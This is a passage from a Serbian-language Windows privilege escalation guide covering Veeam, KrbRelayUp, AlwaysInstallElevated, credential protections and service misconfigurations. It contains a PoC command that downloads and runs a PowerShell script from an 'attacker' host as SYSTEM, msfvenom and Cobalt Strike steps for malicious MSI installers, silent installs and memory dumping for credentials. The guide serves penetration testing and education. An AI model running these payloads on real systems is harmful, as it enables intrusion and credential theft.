- **Najranije ispravljene verzije**: Veeam navodi **11a build 11.0.1.1261 P20230227** i **12 build 12.0.0.1420 P20230223** kao prva ispravljena izdanja; ranija izdanja su pogođena. Četvorodelni broj verzije datoteke sam po sebi ne može da razlikuje nezakrpljenu osnovnu verziju od naknadne zakrpe sa istim brojevima verzije. Proverite identifikator zakrpe u [istoriji verzija proizvođača](https://www.veeam.com/kb2680) pre nego što verziju na granici označite kao ispravljenu.
- **Eksploatacija**: smestite PoC kao što je `VeeamHax.exe` zajedno sa potrebnim Veeam DLL datotekama u isti direktorijum, a zatim pokrenite SYSTEM payload preko lokalnog soketa:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Servis izvršava komandu kao SYSTEM.

Navedeni PoC demonstrira izvršavanje komande kao SYSTEM kada su ispunjeni njegovi dodatni preduslovi; bezbednosno obaveštenje proizvođača opisuje problem otkrivanja kredencijala.

## KrbRelayUp

Prvobitni opis okruženja sa podrazumevanim podešavanjima glasio je:

Ranjivost koja omogućava **lokalno povećanje privilegija** postoji u Windows okruženjima sa **domenom** pod određenim uslovima. Ti uslovi obuhvataju okruženja u kojima **LDAP potpisivanje nije obavezno,** korisnici imaju prava nad sopstvenim objektima koja im omogućavaju da podese **delegiranje ograničeno resursima (RBCD),** kao i mogućnost da korisnici kreiraju računare u domenu. Važno je napomenuti da su ovi **uslovi** ispunjeni pri **podrazumevanim podešavanjima**.

Lokalni Kerberos relay može da omogući da prijava sa nižim privilegijama dovede do upisa u direktorijum koji zahteva više privilegije kada odgovarajući COM server izvrši autentifikaciju, a prosleđeni identitet ima prava nad ciljnim objektom. [Dokumentacija za KrbRelay](https://github.com/cube0x0/KrbRelay) opisuje LDAP upise za RBCD i `msDS-KeyCredentialLink` (kredencijale u senci); KrbRelayUp automatizuje neke od tih putanja. RBCD lanac zahteva odgovarajuća prava za delegiranje i prava nad ciljnim objektom, dok lanac sa kredencijalima u senci zahteva prava za upis ključnih kredencijala i KDC koji podržava autentifikaciju putem sertifikata. Nijedna od tih putanja ne proizlazi samo iz članstva u domenu.

Proverite politiku stvarnog DC-a za [LDAP potpisivanje](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) i [vezivanje kanala za LDAPS](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding), ACL objekta za prosleđeni identitet, kao i nivoe autentifikacije i impersonacije odabrane COM klase. Tip prijave pozivaoca i kontekst kredencijala su važni: WinRM sesija može da se ponaša drugačije od interaktivne prijave ili prijave sa novim kredencijalima. Rutiranje preko firewall-a i OXID-a, kao i instalirana ažuriranja, takođe mogu da promene ishod. Politiku koja to dopušta ili odgovarajući ACL smatrajte razlogom za proveru; pasivno prikupljanje podataka ne treba da pokrene prinudnu COM autentifikaciju, relay autentifikacije niti upise u direktorijum. Kredencijal u senci za mašinski nalog može da dovede do mašinskog tiketa i, samo ako taj nalog ima potrebna prava za replikaciju direktorijuma, do zasebne DCSync putanje.

Pronađite **eksploataciju na** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Za više informacija o toku napada pogledajte [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Ako** su ova 2 registra **omogućena** (vrednost je **0x1**), korisnici sa bilo kojim nivoom privilegija mogu da **instaliraju** (izvrše) `*.msi` datoteke kao NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Metasploit payloadi

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Ako imate meterpreter sesiju, ovu tehniku možete automatizovati pomoću modula **`exploit/windows/local/always_install_elevated`**

### PowerUP

Koristite komandu `Write-UserAddMSI` iz alata PowerUp da u trenutnom direktorijumu napravite Windows MSI binarnu datoteku za eskalaciju privilegija. Ova skripta upisuje unapred kompajliran MSI instalacioni paket koji prikazuje zahtev za dodavanje korisnika u grupu (zato će vam biti potreban GIU pristup):

```
Write-UserAddMSI
```

Samo pokrenite kreiranu binarnu datoteku da biste povećali privilegije.

### <span class="translation-source-anchor" id="msi-wrapper"></span>MSI omotač

Pročitajte ovaj vodič da biste saznali kako da napravite MSI omotač pomoću ovih alata. Imajte na umu da možete da upakujete datoteku „**.bat**“ ako **samo** želite da **izvršavate** **komande u komandnoj liniji**.


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Kreiranje MSI-ja pomoću WIX-a


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Kreiranje MSI-ja pomoću Visual Studio-a

- **Generišite** pomoću Cobalt Strike-a ili Metasploit-a **novi Windows EXE TCP payload** u `C:\privesc\beacon.exe`
- Otvorite **Visual Studio**, izaberite **Kreiraj novi projekat** i unesite „installer“ u polje za pretragu. Izaberite projekat **Čarobnjak za podešavanje** i kliknite na **Dalje**.
- Dajte projektu ime, na primer **AlwaysPrivesc**, koristite **`C:\privesc`** kao lokaciju, izaberite **postavi rešenje i projekat u isti direktorijum** i kliknite na **Kreiraj**.
- Klikćite na **Dalje** dok ne dođete do koraka 3 od 4 (izbor datoteka koje treba uključiti). Kliknite na **Dodaj** i izaberite Beacon payload koji ste upravo generisali. Zatim kliknite na **Završi**.
- Označite projekat **AlwaysPrivesc** u **Istraživaču rešenja** i u **Svojstvima** promenite **TargetPlatform** sa **x86** na **x64**.
  - Možete da promenite i druga svojstva, kao što su **Autor** i **Proizvođač**, što može učiniti da instalirana aplikacija izgleda legitimnije.
- Kliknite desnim tasterom miša na projekat i izaberite **Prikaz > Prilagođene radnje**.
- Kliknite desnim tasterom miša na **Instaliraj** i izaberite **Dodaj prilagođenu radnju**.
- Dvaput kliknite na **Fascikla aplikacije**, izaberite datoteku **beacon.exe** i kliknite na **U redu**. Time ćete obezbediti da se Beacon payload izvrši čim se pokrene instalacioni program.
- U odeljku **Svojstva prilagođene radnje** promenite **Run64Bit** na **True**.
- Na kraju, **izgradite ga**.
  - Ako se prikaže upozorenje `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'`, proverite da li ste platformu postavili na x64.

### <span class="translation-source-anchor" id="msi-installation"></span>Instalacija MSI-ja

Da biste izvršili **instalaciju** zlonamerne datoteke `.msi` **u pozadini:**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Da biste iskoristili ovu ranjivost, možete koristiti: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirusni-programi-i-detektori"></span><span class="translation-source-anchor" id="antivirus-and-detectors"></span>Antivirus i detektori

### <span class="translation-source-anchor" id="podešavanja-nadzora"></span><span class="translation-source-anchor" id="audit-settings"></span>Podešavanja revizije

Ova podešavanja određuju šta se **evidentira**, pa bi trebalo da obratite pažnju.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Za Windows Event Forwarding zanimljivo je znati gde se šalju logovi.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** je namenjen **upravljanju lozinkama lokalnog Administrator naloga** i obezbeđuje da svaka lozinka bude **jedinstvena, nasumično generisana i redovno ažurirana** na računarima pridruženim domenu. Ove lozinke se bezbedno čuvaju u Active Directory-ju i mogu im pristupiti samo korisnici kojima su preko ACL-ova dodeljene dovoljne dozvole, što im omogućava da vide lozinke lokalnih administratora ako su ovlašćeni.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Ako je aktivan, **lozinke u običnom tekstu čuvaju se u LSASS-u** (Local Security Authority Subsystem Service).\
[**Više informacija o WDigest-u na ovoj stranici**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>Zaštita LSA

Počev od **Windows 8.1**, Microsoft je uveo poboljšanu zaštitu za Local Security Authority (LSA) kako bi **blokirao** pokušaje nepouzdanih procesa da **čitaju njegovu memoriju** ili ubacuju kod, čime je dodatno ojačao bezbednost sistema.\
[**Više informacija o zaštiti LSA ovde**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Zaštita akreditiva

**Credential Guard** je uveden u **Windows 10**. Njegova svrha je da zaštiti akreditive sačuvane na uređaju od pretnji kao što su pass-the-hash napadi. [**Više informacija o funkciji Credential Guard dostupno je ovde.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Keširani akreditivi

**Domenske akreditive** potvrđuje **Lokalni bezbednosni autoritet** (LSA), a koriste ih komponente operativnog sistema. Kada registrovani bezbednosni paket potvrdi podatke za prijavljivanje korisnika, obično se uspostavljaju domenski akreditivi za tog korisnika.\
[**Više informacija o keširanim akreditivima ovde**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Korisnici i grupe

### <span class="translation-source-anchor" id="nabrajanje-korisnika-i-grupa"></span><span class="translation-source-anchor" id="enumerate-users--groups"></span>Popišite korisnike i grupe

Trebalo bi da proverite da li neka od grupa čiji ste član ima zanimljive dozvole.

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Privilegovane grupe

Ako **pripadate nekoj privilegovanoj grupi, možda ćete moći da povećate svoje privilegije**. Ovde saznajte više o privilegovanim grupama i kako da ih iskoristite za povećanje privilegija:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Manipulacija tokenima

**Saznajte više** o tome šta je **token** na ovoj stranici: [**Windows tokeni**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Pogledajte sledeću stranicu da biste **saznali više o zanimljivim tokenima** i kako da ih iskoristite:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Prijavljeni korisnici / Sesije

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="korisničke-fascikle"></span><span class="translation-source-anchor" id="home-folders"></span>Kućni direktorijumi

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Politika lozinki

```bash
net accounts
```

### <span class="translation-source-anchor" id="preuzimanje-sadržaja-međuspremnika"></span><span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Preuzmite sadržaj međuspremnika

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Pokrenuti procesi

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Dozvole za datoteke i fascikle

Pre svega, pri nabrajanju procesa **proverite da li u komandnoj liniji procesa ima lozinki**.\
Proverite da li možete **da prepišete neku pokrenutu binarnu datoteku** ili imate dozvole za pisanje u fascikli u kojoj se nalazi binarna datoteka kako biste iskoristili moguće [**napade DLL hijackingom**](dll-hijacking/index.html):

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Uvek proverite da li su pokrenuti [**electron/cef/chromium debageri**; možete ih zloupotrebiti za eskalaciju privilegija](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Debugger listener može biti kratkog veka, pa njegovo odsustvo na jednom pasivnom snimku portova ne dokazuje da nikada nije bio dostupan. Povežite svaki uočeni listener sa njegovim PID-om, vlasnikom procesa i mogućnošću korisnika sa nižim privilegijama da mu pristupi; samo ime aplikacije ili debug flag ne dokazuju da je moguće izvršavanje koda između korisničkih naloga. Neka rutinsko prikupljanje informacija ostane pasivno, bez slanja komandi debuggeru.

**Provera dozvola nad izvršnim datotekama procesa**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Provera dozvola za fascikle u kojima se nalaze binarne datoteke procesa (**[**DLL Hijacking**](dll-hijacking/index.html)**)**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-direktorijumi-dinamičkih-preprocessora"></span><span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Direktorijumi dinamičkih pretprocesora u Snort-u

Snort 2 može da učitava deljene biblioteke iz direktorijuma `dynamicpreprocessor directory` navedenog u konfiguraciji izabranoj pomoću `snort.exe -c <config>`. Za zakazani zadatak ili servis koji pokreće Snort pod drugim nalogom, proverite upravo tu konfiguraciju i ACL navedenog direktorijuma modula. Ako vaš token može da kreira datoteke u tom direktorijumu, tu putanju treba razmotriti kao moguću putanju za izvršavanje koda kada taj zadatak ili servis sledeći put učita module. Proverite efektivne privilegije naloga pod kojim se zadatak ili servis izvršava, aktivnu konfiguraciju, kompatibilnost modula i eventualna ograničenja zabrane pristupa ili deljenja; direktorijum u koji se može pisati sam po sebi ne dokazuje eskalaciju privilegija. [Dokumentacija o dinamičkim pretprocesorima u Snort-u](https://www.snort.org/documents/dpx-readme) opisuje učitavanje modula tokom izvršavanja.

### <span class="translation-source-anchor" id="privilegovani-veb-servis-sa-upisivim-korenom-dokumenata"></span><span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Privilegovani veb-servis sa dokumentnim korenom u koji se može pisati

Na Windows instalaciji Apache-a uporedite putanju do izvršne datoteke servisa i nalog pod kojim se servis izvršava sa `DocumentRoot` u njegovoj aktivnoj konfiguraciji `httpd.conf`. Za uobičajen raspored XAMPP-a proverite `C:\xampp\apache\conf\httpd.conf` i ACL njegovog konfigurisanog dokumentnog korena, često `C:\xampp\htdocs`. Ako korisnik sa nižim privilegijama može da kreira datoteke u tom korenu dok se Apache izvršava kao `LocalSystem`, izvršavanje koda na strani servera može da pređe granicu privilegija na hostu. Potvrdite da servis radi, da se datoteke poslužuju baš sa te putanje i da obrađivač na strani servera obrađuje taj tip datoteke; dokumentni koren u koji se može pisati sam po sebi dokazuje samo mogućnost kreiranja datoteka. Proverite ACL-ove bez pisanja probne datoteke:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

Kod uobičajene WAMP instalacije, servis može da upućuje na putanju koja sadrži verziju `C:\wamp64\bin\apache\apache*\bin\httpd.exe` (ili `C:\wamp\...` za 32-bitni raspored), sa konfiguracijom pored nje u `conf\httpd.conf` i podrazumevanim korenskim direktorijumom `C:\wamp64\www` ili `C:\wamp\www`. Zajedno proverite tačnu izvršnu datoteku servisa, identitet pod kojim se izvršava, efektivni `DocumentRoot` (uključujući proširivanje `${INSTALL_DIR}` i podešavanja virtuelnih hostova koja ga nadjačavaju) i ACL korenskog direktorijuma. To što je WAMP direktorijum upisiv ne znači da se Apache izvršava kao `SYSTEM` niti da izvršava poslatu datoteku. [Apache dokumentuje kako Windows servis bira svoju konfiguraciju](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="upisiv-iis-koren-i-mrežni-identitet-skupa-aplikacija"></span><span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Upisivi korenski direktorijum IIS-a i mrežni identitet aplikacionog pula

Za IIS povežite upisivi fizički direktorijum sa **aktivnim sajtom/aplikacijom** u `applicationHost.config`, a zatim utvrdite njen konfigurisani pul i serverski handler. Kod postavljen u direktorijum iz kog se poslužuju datoteke izvršava se pod identitetom pula samo ako IIS obrađuje taj tip datoteke i ako je ruta dostupna. Proverite efektivno pravo trenutnog korisnika da kreira datoteke, stanje sajta tokom rada, handler i podešavanja za pojedinačne putanje koja nadjačavaju opšta podešavanja pre nego što upisiv direktorijum smatrate mogućnošću za izvršavanje koda.

ASP.NET dinamičko kompajliranje uvodi zasebnu putanju koju treba pregledati: generisane datoteke u aplikacionom direktorijumu za kompajliranje. Podrazumevano je to direktorijum `Temporary ASP.NET Files` unutar odgovarajuće instalacije .NET Framework-a, ali aplikacioni `<compilation tempDirectory>` to može promeniti. [Microsoft dokumentuje lokaciju i poddirektorijume za pojedinačne aplikacije](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) i [preporučuje izolovanje direktorijuma za kompajliranje kada aplikacioni pulovi ne veruju jedni drugima](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Ako token sa nižim privilegijama može da izmeni generisani izvorni kod u kešu **konkretne** aplikacije, utvrdite da li ga ta aplikacija ponovo kompajlira pod privilegovanijim [identitetom radnog procesa](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Sam ACL datoteke ili direktorijuma ne dokazuje izvršavanje koda: povežite keš sa aktivnom aplikacijom, efektivnim tokenom i ACL-om, podešavanjima kompajliranja, identitetom procesa i trenutkom eventualnog ponovnog kompajliranja. Pregledajte samo metapodatke, bez izmena; tokom enumeracije ne pokrećite kompajliranje niti menjajte datoteke keša.

IIS pul konfigurisan kao `ApplicationPoolIdentity` ili `NetworkService` obično se autentifikuje na resursima domena kao **računarska nalog hosta**, iako njegov lokalni token može imati niske privilegije. `LocalSystem` već ima visoke lokalne privilegije, a na mreži takođe koristi računarski nalog; `LocalService` obično predstavlja anonimne mrežne akreditive. Pul `SpecificUser` umesto toga koristi svoj konfigurisani nalog. [Microsoft dokumentuje ove tipove identiteta](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) i [mrežni identitet aplikacionog pula](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Ako podešavanje identiteta nije navedeno, pul može naslediti podrazumevana podešavanja, koja se razlikuju između generacija IIS-a, zato utvrdite efektivnu konfiguraciju umesto da nagađate na osnovu imena pula. Ako se izvršavanje koda ostvari u pulu koji na mreži koristi identitet računarskog naloga, procenite prava **tog konkretnog računara** u direktorijumu. [DCSync](../active-directory-methodology/dcsync.md) zahteva prava na replikaciju u kontekstu imenovanja domena; tiket računarskog naloga ili sama uloga hosta ne dokazuju da ta prava postoje. Pasivna enumeracija treba da obuhvati pregled konfiguracije i ACL-ova bez otpremanja datoteke, sprovođenja mrežne autentifikacije ili zahtevanja tiketa.

Za čitljiv ASP.NET handler koji pokreće pomoćni proces pratite svaku vrednost izvedenu iz zahteva kroz autentifikaciju, dešifrovanje, validaciju i sastavljanje komande. Handler koji dodaje dekodirani token u `ProcessStartInfo("cmd", "/c ...")` može omogućiti da metakarakteri komandne ljuske promene komandu; [Microsoft dokumentuje specijalne znakove za `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Utvrdite da li pozivalac kome se ne veruje zaista može da utiče na dekodiranu vrednost i pristupi handleru, a zatim utvrdite efektivni identitet aplikacionog pula ili identitet dobijen impersonacijom, kao i identitet pod kojim se izvršava podređeni proces. Čitljiv red izvornog koda, servis koji sluša na localhost-u ili slabost u formatu tokena sami po sebi ne dokazuju privilegovano izvršavanje komandi. Tokom pasivne enumeracije pregledajte izvorni kod i konfiguraciju pula bez slanja falsifikovanih zahteva ili pokretanja pomoćnog procesa.

Kod PHP servisa na Windows-u, putanja koju kontroliše zahtev i koja se prosleđuje u [`include` ili `require`](https://www.php.net/manual/en/function.include.php) može dovesti do izvršavanja PHP datoteke koju može da menja korisnik sa nižim privilegijama, pod identitetom radnog procesa. Potvrdite da zahtev može da stigne do tog iskaza, da razrešena putanja označava datoteku koju korisnik sa nižim privilegijama može da menja i koju radni proces može da čita, da primenljiva PHP ograničenja putanja dozvoljavaju uključivanje i da se radni proces zaista izvršava sa višim privilegijama. Servis koji sluša samo na loopback adresi ili upisiva datoteka sami po sebi ne uspostavljaju ovaj lanac; tokom pasivne enumeracije pregledajte izvorni kod, identitet servisa i ACL-ove datoteka bez pozivanja endpoint-a.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Pronalaženje lozinki u memoriji

Možete napraviti dump memorije pokrenutog procesa pomoću alata **procdump** iz paketa sysinternals. Servisi kao što je FTP imaju **akreditive u čitljivom tekstu u memoriji**; pokušajte da napravite dump memorije i pročitate akreditive.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="nesigurne-gui-aplikacije"></span><span class="translation-source-anchor" id="insecure-gui-apps"></span>Nebezbedne GUI aplikacije

**Aplikacije koje rade kao SYSTEM mogu omogućiti korisniku da pokrene CMD ili pregleda direktorijume.**

Primer: „Windows Help and Support“ (Windows + F1), potražite „command prompt“, pa kliknite na „Click to open Command Prompt“.

### <span class="translation-source-anchor" id="uvoz-projektnih-datoteka-s-privilegijama"></span><span class="translation-source-anchor" id="privileged-project-file-import"></span>Uvoz projektnih datoteka sa povišenim privilegijama

Aplikacija koja automatski otvara projekte iz direktorijuma za preuzimanje u koji korisnik sa nižim privilegijama može da upisuje prelazi granicu poverenja prema ulaznim podacima pod nalogom koji obavlja uvoz. Proverite **tačnu putanju na koju je moguće upisivati**, proces ili zadatak koji je otvara, njegov efektivni identitet i verziju parsera. [Raniji problem pri otvaranju i obnavljanju Ghidra projekata](https://github.com/NationalSecurityAgency/ghidra/issues/71) omogućavao je XML spoljne entitete u metapodacima projekta; mrežni entitet na Windowsu mogao je da izazove autentifikaciju sa naloga koji obavlja uvoz ako to [pravila za odlazni SMB i NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) dozvoljavaju. To je naznaka izlaganja akreditiva, a ne neposredan administratorski pristup: odgovor mora biti upotrebljiv kroz zasebnu putanju za koju postoji ovlašćenje ili koja je ranjiva, a aktuelne verzije treba proceniti prema tome da li je odgovarajuća zakrpa zaista primenjena. Ne otvarajte namenski pripremljen projekat tokom pasivnog popisivanja; pregledajte tok uvoza i ACL-ove.

## <span class="translation-source-anchor" id="services"></span>Servisi

Pravo [`SC_MANAGER_CREATE_SERVICE` objekta Service Control Manager (SCM)](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) odvojeno je od prava nad postojećim servisom. Uspešan zahtev za pristup [`OpenSCManager` tom pravu samo za čitanje](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) jeste razlog za dalju proveru, a ne dokaz da novi servis može da se pokrene. [`CreateService` vraća handle](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) sa pravima pristupa servisu zatraženim pri kreiranju; kasnije ponovno otvaranje servisa podrazumeva zasebnu proveru pristupa i može da ne uspe čak i kada bi prvobitni handle mogao da se koristi. Zasebno proverite efektivni lokalni ili udaljeni token, dodeljena prava handle-a, nalog servisa, pravila pokretanja i putanju izvršne datoteke. Ne kreirajte i ne pokrećite servis tokom pasivnog popisivanja.

Za putanju instalacije servisa na udaljenom sistemu, povežite ta SCM prava sa deljenim resursom na ciljnom sistemu u koji **ista mrežna prijava** može da upisuje, njegovim osnovnim NTFS ACL-om i lokalnom putanjom izvršne datoteke koju nalog servisa može da pokrene. Nalog koji nije administratorski može da pređe ovu granicu ako postoje i neuobičajeno široka SCM prava i putanja za postavljanje datoteke; administratorski deljeni resurs nije neophodan preduslov. Sam pristup za upis u deljeni resurs, ili sama mogućnost kreiranja servisa preko SCM-a, ne dokazuju da novi servis može da se pokrene pod identitetom sa višim privilegijama.

Postojeći servis može da poziva pomoćnu izvršnu datoteku pri pokretanju, gašenju ili drugom događaju životnog ciklusa, čak i kada taj pomoćni program nije naveden u njegovom `ImagePath`. Ako se ime pomoćnog programa razrešava u direktorijum u koji korisnik sa nižim privilegijama može da upisuje, a servis radi pod identitetom sa višim privilegijama, nedostajuća pomoćna datoteka je potencijalni kandidat za zamenu pod određenim uslovima. Potvrdite **stvarni kod servisa ili dokumentovani poziv pomoćnog programa**, razrešenu putanju izvršne datoteke i redosled pretrage, prava za kreiranje u direktorijumu, identitet servisa i dostupan okidač životnog ciklusa. Direktorijum servisa u koji je moguće upisivati ili sama nedostajuća datoteka ne dokazuju da servis učitava tu datoteku; pasivni pregled ne treba da pokreće ni zaustavlja servis.

Za postojeći servis, [`SERVICE_START` omogućava prosleđivanje argumenata u `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); to se razlikuje od [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Pregledajte kod servisa ili njegov dokumentovani interfejs pre nego što pristup za pokretanje protumačite kao nešto više od prava upravljanja. Ako servis koristi argument koji bira pozivalac kao putanju za evidenciju ili izvoz, proverite identitet servisa, tačan tok od argumenta do upisa, ograničenja putanje i dozvole **kreirane datoteke**. Upis u zaštićeni direktorijum može da dovede do eskalacije samo ako postoji zaseban privilegovani proces koji koristi ili učitava tu datoteku; sama mogućnost upisa u evidenciju ili pravo pokretanja nisu dovoljni. Pasivno popisivanje ne treba da pokreće servis niti da kreira probnu datoteku.

Kod NSClient++ agenta za nadzor, čitljiv `nsclient.ini` je **razlog za pregled konfiguracije**: može da sadrži veb akreditive, dok `boot.ini` može da preusmeri konfiguraciju na drugo mesto. Proverite stvarni nalog servisa, WEB listener i pravila pristupa, kao i to da li autentifikovana uloga može da menja podešavanja ili skripte. Izvršavanje sa povišenim privilegijama dodatno zahteva `CheckExternalScripts` (ili drugu omogućenu putanju izvršavanja), efektivno pravo za registrovanje ili izmenu komande i okidač koji je pokreće pod identitetom servisa. Listener ograničen na loopback i dalje može biti dostupan lokalnom korisniku, ali sama putanja datoteke, lozinka ili listener ne dokazuju postojanje tih prava. Tokom pasivnog popisivanja pregledajte metapodatke i dozvole bez prikazivanja tajni ili pozivanja veb API-ja. Pogledajte [raspored datoteka NSClient++-a](https://nsclient.org/docs/concepts/file-layout/), [smernice za bezbednost veba i skripti](https://nsclient.org/docs/setup/securing/) i [konfiguraciju spoljnih skripti](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

Za servis čiji je `ImagePath` `nssm.exe`, pregledajte stvarni nalog pod kojim se servis izvršava i njegovu vrednost `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`: [NSSM tu čuva podređenu aplikaciju](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), dok je `AppDirectory` njen konfigurisani radni direktorijum. Proverite ACL-ove podređene izvršne datoteke i njenog nadređenog direktorijuma pre nego što dozvole omotača protumačite kao celokupnu bezbednosnu granicu servisa. Lokalna WCF ili SOAP krajnja tačka koju izlaže ta podređena aplikacija zaseban je razlog za proveru: potvrdite da je listener dostupan korisniku sa nižim privilegijama, da tačno određena operacija prihvata njegov ulaz i da podređena aplikacija servisa izvršava nebezbednu operaciju pod identitetom sa višim privilegijama. Sam nalog servisa, URL krajnje tačke ili putanja u koju je moguće upisivati ne dokazuju eskalaciju; izbegavajte pozivanje operacija servisa tokom pasivnog popisivanja.

